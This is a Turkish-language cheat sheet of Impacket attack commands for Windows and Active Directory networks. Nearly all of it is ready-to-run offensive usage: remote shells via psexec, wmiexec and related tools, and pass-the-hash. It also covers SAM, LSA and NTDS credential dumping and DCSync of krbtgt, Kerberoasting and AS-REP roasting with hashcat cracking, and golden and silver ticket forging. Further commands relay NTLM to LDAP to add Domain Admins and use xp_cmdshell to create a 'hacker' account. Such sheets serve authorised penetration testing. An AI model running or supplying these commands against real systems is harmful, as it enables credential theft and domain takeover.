# Impacket Örnekleri Kopya Kağıdı

> Impacket, ağ protokolleriyle çalışmak için hazırlanmış bir Python sınıfları koleksiyonudur. Tüm araçlar `impacket/examples/` dizininde yer alır.
> 
> **Kimlik doğrulama biçimi:** `domain/user:password@target` veya pass-the-hash için `-hashes LM:NT` kullanın.

---

## Uzaktan Komut Çalıştırma

### psexec.py
SMB üzerinden tam etkileşimli kabuk (servis oluşturur).
```bash
psexec.py domain/user:password@192.168.1.10
psexec.py domain/user@192.168.1.10 -hashes :ntlmhash
psexec.py domain/user:password@192.168.1.10 "whoami"
```

### smbexec.py
Diskte çalıştırılabilir dosya bırakmadan SMB üzerinden kabuk (servis + çıktı dosyası kullanır).
```bash
smbexec.py domain/user:password@192.168.1.10
smbexec.py -hashes :ntlmhash domain/user@192.168.1.10
```

### wmiexec.py
WMI üzerinden komut çalıştırma. Yarı etkileşimli kabuk, servis oluşturmaz.
```bash
wmiexec.py domain/user:password@192.168.1.10
wmiexec.py domain/user:password@192.168.1.10 "ipconfig /all"
wmiexec.py -hashes :ntlmhash domain/user@192.168.1.10
```

### atexec.py
Görev Zamanlayıcı (Task Scheduler) üzerinden komut çalıştırma.
```bash
atexec.py domain/user:password@192.168.1.10 "whoami"
atexec.py -hashes :ntlmhash domain/user@192.168.1.10 "net user"
```

### dcomexec.py
DCOM nesneleri (MMC20, ShellWindows, ShellBrowserWindow) üzerinden komut çalıştırma.
```bash
dcomexec.py domain/user:password@192.168.1.10 "whoami"
dcomexec.py -object MMC20 domain/user:password@192.168.1.10 "calc.exe"
```

---

## SMB / Dosya İşlemleri

### smbclient.py
Paylaşımlara göz atmak ve dosya aktarmak için etkileşimli SMB istemcisi.
```bash
smbclient.py domain/user:password@192.168.1.10
smbclient.py -hashes :ntlmhash domain/user@192.168.1.10

# Kabuk içinde:
# shares          — paylaşımları listele
# use C$          — paylaşıma bağlan
# ls              — dosyaları listele
# get file.txt    — dosya indir
# put file.txt    — dosya yükle
```

### smbserver.py
Dosya sunmak için hızlı bir SMB sunucusu başlatır.
```bash
smbserver.py SHARENAME /path/to/serve
smbserver.py -smb2support SHARENAME /tmp/files
smbserver.py -username user -password pass SHARENAME /tmp/files
```

---

## Kimlik Bilgisi Dökümü (Credential Dumping)

### secretsdump.py
SAM, LSA gizli anahtarları ve NTDS.dit hash değerlerini uzaktan veya dosyalardan çeker.
```bash
# Uzaktan SAM + LSA dökümü
secretsdump.py domain/user:password@192.168.1.10

# Pass-the-Hash
secretsdump.py -hashes :ntlmhash domain/user@192.168.1.10

# DCSync — tüm domain hash değerlerini dök (DC gerektirir)
secretsdump.py -just-dc domain/user:password@dc.domain.local

# DCSync ile yalnızca NTLM hash değerlerini dök
secretsdump.py -just-dc-ntlm domain/user:password@dc.domain.local

# DCSync ile belirli bir kullanıcıyı dök
secretsdump.py -just-dc-user krbtgt domain/user:password@dc.domain.local

# Çevrimdışı dosyalardan (SYSTEM + SAM veya NTDS.dit)
secretsdump.py -sam SAM -system SYSTEM LOCAL
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL
```

---

## Kerberos Saldırıları

### GetTGT.py
TGT talep eder ve `.ccache` dosyası olarak kaydeder.
```bash
GetTGT.py domain.local/user:password
GetTGT.py domain.local/user -hashes :ntlmhash
GetTGT.py domain.local/user -aesKey <aes256key>

# Bileti kullan
export KRB5CCNAME=user.ccache
```

### GetST.py
Servis Bileti (TGS) talep eder. S4U2Self/S4U2Proxy destekler.
```bash
GetST.py domain.local/svcaccount:password -spn cifs/target.domain.local
GetST.py domain.local/svcaccount -hashes :hash -spn cifs/target.domain.local

# S4U2Self + S4U2Proxy (yönetici kimliğine bürünme)
GetST.py domain.local/svcaccount:password -spn cifs/target.domain.local -impersonate administrator
```

### GetUserSPNs.py
Kerberoasting — SPN sahibi hesapları bulur ve TGS talep eder.
```bash
# Kerberoast yapılabilir hesapları listele
GetUserSPNs.py domain.local/user:password

# Kırma işlemi için hash değerlerini talep et
GetUserSPNs.py domain.local/user:password -request

# Çıktıyı dosyaya kaydet
GetUserSPNs.py domain.local/user:password -request -outputfile kerb_hashes.txt

# Doğrudan DC kullan
GetUserSPNs.py domain.local/user:password -dc-ip 192.168.1.1 -request
```

Hashcat ile kırma:
```bash
hashcat -m 13100 kerb_hashes.txt wordlist.txt
```

### GetNPUsers.py
AS-REP Roasting — ön kimlik doğrulaması (pre-auth) gerektirmeyen kullanıcıları bulur.
```bash
# Kimlik bilgileri ile
GetNPUsers.py domain.local/user:password -request

# Kimlik bilgileri olmadan (kullanıcı listesi gerekir)
GetNPUsers.py domain.local/ -usersfile users.txt -no-pass

# Hashcat için çıktı
GetNPUsers.py domain.local/ -usersfile users.txt -no-pass -format hashcat -outputfile asrep.txt

# DC belirt
GetNPUsers.py domain.local/ -usersfile users.txt -dc-ip 192.168.1.1 -no-pass
```

Hashcat ile kırma:
```bash
hashcat -m 18200 asrep.txt wordlist.txt
```

### ticketer.py
Golden veya Silver Ticket oluşturur.
```bash
# Golden Ticket (krbtgt hash + domain SID gerekir)
ticketer.py -nthash <krbtgt_ntlm> -domain-sid S-1-5-21-... -domain domain.local fakeadmin

# Silver Ticket (servis hash değeri gerekir)
ticketer.py -nthash <service_ntlm> -domain-sid S-1-5-21-... -domain domain.local -spn cifs/target.domain.local fakeadmin

# Bileti kullan
export KRB5CCNAME=fakeadmin.ccache
```

### raiseChild.py
Alt domain'den üst domain'e otomatik yetki yükseltme.
```bash
raiseChild.py domain.local/childadmin:password
raiseChild.py -hashes :ntlmhash domain.local/childadmin
```

---

## Keşif ve LDAP

### GetADUsers.py
Active Directory kullanıcı hesaplarını listeler.
```bash
GetADUsers.py domain.local/user:password -all
GetADUsers.py domain.local/user:password
```

### ldapdomaindump (Impacket LDAP üzerinden)
```bash
# ldapdomaindump aracını ayrı kullanın veya şu şekilde sorgulayın:
python3 -m impacket.examples.GetADUsers -all domain.local/user:password
```

### samrdump.py
SAMR protokolü üzerinden kullanıcıları, grupları ve paylaşımları listeler.
```bash
samrdump.py domain/user:password@192.168.1.10
samrdump.py -hashes :ntlmhash domain/user@192.168.1.10
```

### rpcdump.py
Hedefteki RPC uç noktalarını listeler.
```bash
rpcdump.py 192.168.1.10
rpcdump.py domain/user:password@192.168.1.10
```

### lookupsid.py
Domain kullanıcılarını ve gruplarını tespit etmek için SID taraması yapar.
```bash
lookupsid.py domain/user:password@192.168.1.10
lookupsid.py -hashes :ntlmhash domain/user@192.168.1.10 0xfff
```

---

## Ağ Saldırıları / MITM

### ntlmrelayx.py
Yakalanan NTLM kimlik doğrulamalarını diğer servislere iletir (relay).
```bash
# SMB'ye relay (SAM dökümü)
ntlmrelayx.py -tf targets.txt -smb2support

# Relay et ve komut çalıştır
ntlmrelayx.py -tf targets.txt -smb2support -c "whoami"

# LDAP'a relay (kullanıcıyı Domain Admins grubuna ekle)
ntlmrelayx.py -tf targets.txt -smb2support -t ldap://dc.domain.local

# Etkileşimli SOCKS modu
ntlmrelayx.py -tf targets.txt -smb2support -socks
```

### responder (ntlmrelayx ile birlikte kullanılır)
```bash
# ntlmrelayx ile çakışmayı önlemek için Responder'da SMB + HTTP'yi devre dışı bırak
responder -I eth0 -rdw
```

---

## MS-SQL

### mssqlclient.py
MSSQL sunucularına bağlanır ve etkileşime geçer.
```bash
mssqlclient.py domain/user:password@192.168.1.10
mssqlclient.py domain/user:password@192.168.1.10 -windows-auth
mssqlclient.py -hashes :ntlmhash domain/user@192.168.1.10 -windows-auth

# Kabuk içinde:
# SQL> enable_xp_cmdshell
# SQL> xp_cmdshell whoami
# SQL> xp_cmdshell "net user hacker P@ss /add"
```

---

## Yaygın Parametreler Referansı

| Parametre | Açıklama |
|------|-------------|
| `-hashes LM:NT` | Pass-the-Hash kimlik doğrulaması |
| `-no-pass` | Parola olmadan (AS-REP / anonim için) |
| `-k` | Kerberos kimlik doğrulaması kullan (ccache gerekir) |
| `-dc-ip` | Domain Controller IP adresini belirt |
| `-target-ip` | Hedef IP adresini hostname'den ayrı belirt |
| `-port` | Varsayılan portu değiştir |
| `-debug` | Ayrıntılı hata ayıklama (debug) çıktısı |
| `-outputfile` | Çıktıyı dosyaya kaydet |
| `-just-dc` | DCSync modu (secretsdump) |
| `-just-dc-ntlm` | DCSync, yalnızca NTLM |
| `-ts` | Çıktıya zaman damgası ekle |

---

## Ortam Kurulum İpuçları

```bash
# Kullanım için Kerberos biletini ayarla
export KRB5CCNAME=/path/to/ticket.ccache

# Bileti herhangi bir Impacket aracıyla kullan
wmiexec.py -k -no-pass domain/user@target.domain.local

# Impacket kurulumu
pip install impacket
# veya kaynak koddan
git clone https://github.com/fortra/impacket && cd impacket && pip install .
```
